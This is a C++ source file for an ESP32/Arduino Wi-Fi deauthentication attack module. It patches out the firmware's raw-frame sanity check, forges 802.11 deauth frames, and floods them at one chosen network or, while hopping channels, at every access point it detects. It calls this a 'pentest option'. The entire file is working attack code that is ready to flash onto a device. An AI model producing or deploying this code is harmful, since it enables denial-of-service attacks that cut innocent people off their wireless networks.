#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>
#include "types.h"
#include "deauth.h"
#include "definitions.h" // Includes deauth_module_active and handshake_module_active declarations

// Global flags to control module activity within the unified sniffer
bool deauth_module_active = false;

deauth_frame_t deauth_frame;
int deauth_type = 0;
int eliminated_stations;
uint8_t target_channel = 1;

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3)
{
  return 0;
}

wifi_promiscuous_filter_t filt = {
    .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA};

// Unified promiscuous sniffer callback
IRAM_ATTR void unified_promiscuous_sniffer(void *buf, wifi_promiscuous_pkt_type_t type)
{
  if (deauth_module_active)
  {
    sniffer(buf, type); // Call deauth sniffer logic
  }
}

void create_deauth_frame(uint8_t *receiver, uint8_t *transmitter, uint8_t *bssid, uint16_t reason)
{
  memset(&deauth_frame, 0, sizeof(deauth_frame_t));

  deauth_frame.frame_control[0] = 0xC0; // Deauthentication frame
  deauth_frame.frame_control[1] = 0x00;
  deauth_frame.duration[0] = 0x00;
  deauth_frame.duration[1] = 0x00;

  memcpy(deauth_frame.receiver, receiver, 6);
  memcpy(deauth_frame.transmitter, transmitter, 6);
  memcpy(deauth_frame.bssid, bssid, 6);

  deauth_frame.fragment_sequence[0] = 0x00;
  deauth_frame.fragment_sequence[1] = 0x00;
  deauth_frame.reason = reason;
}

void send_deauth_frames(uint8_t *target_mac, uint8_t *ap_mac, uint8_t *bssid_mac)
{
  create_deauth_frame(target_mac, ap_mac, bssid_mac, 7); // Reason 7: Class 3 frame received from nonassociated STA

  for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
  {
    esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame_t), false);
    delay(1);
  }

  eliminated_stations++;
}

IRAM_ATTR void sniffer(void *buf, wifi_promiscuous_pkt_type_t type)
{
  if (type != WIFI_PKT_MGMT)
    return;

  const wifi_promiscuous_pkt_t *packet = (wifi_promiscuous_pkt_t *)buf;
  const uint8_t *frame = packet->payload;

  if (packet->rx_ctrl.sig_len < 24)
    return;

  uint8_t frame_subtype = frame[0] & 0xF0;
  if (frame_subtype != 0x80)
    return; // Only look at Beacon frames

  uint8_t *dest = (uint8_t *)&frame[4];
  uint8_t *src = (uint8_t *)&frame[10];
  uint8_t *bssid = (uint8_t *)&frame[16];

  if (deauth_type == 0)
  { // Single target
    if (memcmp(bssid, deauth_frame.transmitter, 6) == 0)
    {
      send_deauth_frames(src, deauth_frame.transmitter, deauth_frame.transmitter);
    }
  }
  else
  { // All targets
    // For a beacon frame, src and bssid are the AP's MAC address.
    // Send a broadcast deauthentication frame from this AP.
    send_deauth_frames((uint8_t *)"\xFF\xFF\xFF\xFF\xFF\xFF", src, bssid);
  }
}

void start_deauth(int wifi_number, int attack_type, uint16_t reason)
{
  eliminated_stations = 0;
  deauth_type = attack_type;

  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_MODE_STA);
  delay(100);

  // Set this module as active
  deauth_module_active = true;

  // Register the unified promiscuous sniffer
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&filt); // Use the broader filter defined in deauth.cpp
  esp_wifi_set_promiscuous_rx_cb(unified_promiscuous_sniffer);

  if (deauth_type == 0)
  { // Single target
    DEBUG_PRINT("Starting Deauth-Attack on network: ");
    DEBUG_PRINTLN(WiFi.SSID(wifi_number));

    target_channel = WiFi.channel(wifi_number);
    esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);
    delay(50); // Give some time for the channel to settle

    uint8_t *ap_bssid = WiFi.BSSID(wifi_number);
    if (!ap_bssid)
      return; // Should not happen if SSID is valid

    memcpy(deauth_frame.transmitter, ap_bssid, 6);
    memcpy(deauth_frame.bssid, ap_bssid, 6);

    send_deauth_frames((uint8_t *)"\xFF\xFF\xFF\xFF\xFF\xFF", ap_bssid, ap_bssid);
  }
  else
  { // All targets (pentest option)
    DEBUG_PRINTLN("Starting Deauth-Attack on all detected stations!");
    WiFi.softAPdisconnect(); // Ensure AP mode is not active if it was

    // Implement blocking channel hopping
    for (uint8_t channel = 1; channel <= CHANNEL_MAX; ++channel)
    {
      esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
      DEBUG_PRINTF("Hopping to channel %d\n", channel);
      delay(100); // Stay on channel for 100ms to allow sniffer to capture frames
    }
  }
}

void send_deauth_continuous_frames(uint8_t *target_mac, uint8_t *ap_mac, uint8_t *bssid_mac)
{
  create_deauth_frame(target_mac, ap_mac, bssid_mac, 7);

  for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
  {
    esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame_t), false);
    delay(1);
  }
}

void stop_deauth()
{
  DEBUG_PRINTLN("Stopping Deauth-Attack..");
  deauth_module_active = false; // Deactivate this module

  // If no modules are active, disable promiscuous mode entirely
  if (!deauth_module_active)
  {
    esp_wifi_set_promiscuous(false);
  }
}